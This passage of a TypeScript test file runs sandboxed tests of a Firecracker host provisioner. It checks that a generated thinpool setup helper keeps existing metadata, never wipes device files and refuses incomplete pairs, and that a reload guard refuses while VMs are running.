    ])("leaves %s alone", (_name, semaphore) => {
      const { runScript, semaphores, journal } = host(semaphore);
      expect(runScript(helper ?? "exit 9")).toMatchObject({ status: 0, stderr: "" });
      expect(semaphores()).toBe(1);
      expect(journal()).toBe("");
    });
  });

  describe("the generated thinpool setup helper", () => {
    const provisioner = repoFile("deploy", "provision-firecracker-host.sh").toString("utf8");
    const helper = provisioner.match(/<<'THINPOOL'\n([\s\S]*?)\nTHINPOOL\n/)?.[1];
    const metadata = Buffer.concat([Buffer.from("THIN_METADATA"), Buffer.alloc(8192, 0x5a)]);

    function poolSandbox(backing: "file" | "device") {
      expect(helper).toBeDefined();
      const root = mkdtempSync(path.join(tmpdir(), "rc-thinpool-"));
      sandboxes.push(root);
      const bin = path.join(root, "bin");
      mkdirSync(bin);
      const data = path.join(root, "data.img");
      const meta = path.join(root, "meta.img");
      const log = path.join(root, "commands.log");
      const active = path.join(root, "active");
      const envFile = path.join(root, "thinpool.env");
      writeFileSync(
        envFile,
        [
          "RC_THIN_POOL=runner-center-thinpool",
          `RC_POOL_BACKING=${backing}`,
          `RC_POOL_DATA_IMAGE='${data}'`,
          `RC_POOL_META_IMAGE='${meta}'`,
          `RC_POOL_DATA_DEVICE='${data}'`,
          `RC_POOL_META_DEVICE='${meta}'`,
          "RC_POOL_DATA_GIB=32",
        ].join("\n"),
      );
      const script = path.join(root, "thinpool-setup.sh");
      writeFileSync(script, helper!.replace(". /etc/runner-center/thinpool.env", `. '${envFile}'`));
      // All device commands operate only on regular files in this sandbox. In particular,
      // the dd stub reproduces the old first-block wipe, rather than hiding it with a no-op.
      const stub = `#!${process.execPath}
import fs from "node:fs";
import path from "node:path";
const command = path.basename(process.argv[1]);
const args = process.argv.slice(2);
const root = process.env.RC_TEST_POOL_ROOT;
fs.appendFileSync(path.join(root, "commands.log"), command + " " + args.join(" ") + "\\n");
switch (command) {
  case "dmsetup":
    if (args[0] === "info") process.exit(fs.existsSync(path.join(root, "active")) ? 0 : 1);
    if (args[0] === "table") process.exit(0); // A reboot loses the in-memory table.
    if (args[0] !== "create") process.exit(2);
    if (fs.existsSync(path.join(root, "fail-create"))) process.exit(1);
    fs.writeFileSync(path.join(root, "active"), "");
    break;
  case "losetup":
    if (args[0] === "-j") process.exit(0);
    if (args[0] === "--direct-io=on") {
      // Record that the device was switched to direct I/O.
      fs.writeFileSync(path.join(root, "direct-io-" + path.basename(args[1])), "");
      break;
    }
    if (args[0] !== "--find" || args[1] !== "--show") process.exit(2);
    console.log(args.at(-1)); // The regular file stands in for its loop device.
    break;
  case "blockdev":
    if (args[0] === "--getsz") console.log(64);
    else if (args[0] === "--getsize64") console.log(fs.statSync(args[1]).size);
    else process.exit(2);
    break;
  case "thin_check":
    process.exit(fs.readFileSync(args.at(-1)).subarray(0, 13).toString() === "THIN_METADATA" ? 0 : 1);
  case "truncate":
    fs.writeFileSync(args.at(-1), Buffer.alloc(16384));
    break;
  case "dd": {
    const target = args.find(arg => arg.startsWith("of="))?.slice(3);
    if (!target || !target.startsWith(root + path.sep)) process.exit(2);
    const fd = fs.openSync(target, "r+");
    fs.writeSync(fd, Buffer.alloc(4096), 0, 4096, 0);
    fs.closeSync(fd);
    break;
  }
  default: process.exit(2);
}
`;
      for (const command of ["dmsetup", "losetup", "blockdev", "thin_check", "truncate", "dd"]) {
        writeExecutable(path.join(bin, command), stub);
      }
      return {
        data,
        meta,
        active,
        root,
        log: () => readLog(log),
        run: () =>
          spawnSync("bash", [script], {
            encoding: "utf8",
            env: { PATH: `${bin}:/usr/bin:/bin`, RC_TEST_POOL_ROOT: root },
          }),
      };
    }

    for (const backing of ["file", "device"] as const) {
      it(`preserves ${backing}-backed metadata across reboot and repeated setup`, () => {
        const pool = poolSandbox(backing);
        writeFileSync(pool.data, "existing snapshot data");
        writeFileSync(pool.meta, metadata);
        for (let boot = 0; boot < 2; boot++) {
          rmSync(pool.active, { force: true });
          const result = pool.run();
          expect(result.status, result.stderr).toBe(0);
          expect(readFileSync(pool.meta)).toEqual(metadata);
          expect(readFileSync(pool.data, "utf8")).toBe("existing snapshot data");
          const repeat = pool.run();
          expect(repeat.status, repeat.stderr).toBe(0);
          expect(readFileSync(pool.meta)).toEqual(metadata);
        }
        expect(pool.log().match(/dmsetup create/g)).toHaveLength(2);
        expect(pool.log()).not.toMatch(/\bdd |\btruncate /);
        // A file-backed pool runs its loop devices with direct I/O.
        if (backing === "file") {
          expect(pool.log()).toMatch(/losetup --find --show --direct-io=on /);
        }
      });
    }

    it("initializes a newly created file pair without wiping it", () => {
      const pool = poolSandbox("file");
      const result = pool.run();
      expect(result.status, result.stderr).toBe(0);
      expect(pool.log()).toContain("dmsetup create runner-center-thinpool");
      expect(pool.log()).not.toMatch(/\bdd |\bthin_check /);
    });

    it("initializes a fully zero dedicated pair after checking it", () => {
      const pool = poolSandbox("device");
      writeFileSync(pool.data, Buffer.alloc(8192));
      writeFileSync(pool.meta, Buffer.alloc(8192));
      const result = pool.run();
      expect(result.status, result.stderr).toBe(0);
      expect(pool.log()).toContain("thin_check -q");
      expect(pool.log()).toContain("dmsetup create runner-center-thinpool");
    });

    it("refuses a nonzero dedicated pair without valid metadata", () => {
      const pool = poolSandbox("device");
      const unrelated = Buffer.concat([Buffer.alloc(4096), Buffer.from("other filesystem")]);
      writeFileSync(pool.data, "existing data");
      writeFileSync(pool.meta, unrelated);
      const result = pool.run();
      expect(result.status).toBe(1);
      expect(result.stderr).toContain("refusing to initialize");
      expect(readFileSync(pool.meta)).toEqual(unrelated);
      expect(pool.log()).not.toMatch(/dmsetup create|\bdd /);
    });

    it("refuses to replace one missing half of a file pair", () => {
      const pool = poolSandbox("file");
      writeFileSync(pool.data, "existing data");
      const result = pool.run();
      expect(result.status).toBe(1);
      expect(result.stderr).toContain("incomplete or non-regular");
      expect(existsSync(pool.meta)).toBe(false);
      expect(pool.log()).not.toMatch(/dmsetup create|\btruncate /);
    });
  });

  // Loading the table file starts with `delete table`, which strips every running guest's
  // per-guest sets, so the provisioner refuses while Firecracker VMs run and says how to drain.
  describe("the Firecracker provisioner with guests running", () => {
    const provisioner = repoFile("deploy", "provision-firecracker-host.sh").toString("utf8");
    const start = provisioner.indexOf("refuse_reload_under_running_guests() {");
    const guard = provisioner.slice(start, provisioner.indexOf("\n}\n", start) + 3);

    function runGuard(pids: string[], force: boolean) {
      const bin = mkdtempSync(path.join(tmpdir(), "rc-fc-guard-"));
      sandboxes.push(bin);
      // pgrep exits 1 when nothing matches, as the real one does.
      writeFileSync(
        path.join(bin, "pgrep"),
        `#!/bin/sh\n[ "$1 $2" = "-x firecracker" ] || exit 2\n${
          pids.length > 0 ? `printf '%s\\n' ${pids.join(" ")}` : "exit 1"
        }\n`,
      );
      chmodSync(path.join(bin, "pgrep"), 0o755);
      const script = [
        "set -euo pipefail",
        "fail() { printf 'error: %s\\n' \"$1\" >&2; exit 1; }",
        "note() { printf '    %s\\n' \"$1\"; }",
        "RUNTIME_UNIT=runner-center-runtime.service",
        `FORCE_NETWORK_RELOAD=${force ? 1 : 0}`,
        guard,
        "refuse_reload_under_running_guests",
        "echo reached-the-reload",
      ].join("\n");
      return spawnSync("bash", ["-c", script], {
        encoding: "utf8",
        env: { PATH: `${bin}:/usr/bin:/bin` },
      });
    }

    it("is called before the host is changed", () => {
      expect(start).toBeGreaterThan(0);
      const call = provisioner.indexOf("\nrefuse_reload_under_running_guests\n");
      expect(call).toBeGreaterThan(0);
      expect(call).toBeLessThan(provisioner.indexOf("step 'Loading kernel modules"));
      expect(call).toBeLessThan(provisioner.indexOf('nft -f "$RC_ETC_DIR/nftables.rc.conf"'));
    });

    it("refuses with running VMs and says how to drain", () => {
      const result = runGuard(["4242", "4243"], false);
      expect(result.status).toBe(1);
      expect(result.stdout).not.toContain("reached-the-reload");
      expect(result.stderr).toContain("2 Firecracker VMs are running");
      expect(result.stderr).toContain("sudo systemctl stop runner-center-runtime.service");
      expect(result.stderr).toContain("take-the-only-worker-away.md");
      expect(result.stderr).toContain("--force-network-reload");
    });

    it("goes ahead with no VMs running", () => {
      const result = runGuard([], false);
      expect(result.status, result.stderr).toBe(0);
      expect(result.stdout).toContain("reached-the-reload");
    });

    it("goes ahead when forced, and says the jobs end", () => {
      const result = runGuard(["4242"], true);
      expect(result.status, result.stderr).toBe(0);
      expect(result.stdout).toContain("1 Firecracker VMs running");
      expect(result.stdout).toContain("reached-the-reload");
    });
  });
});
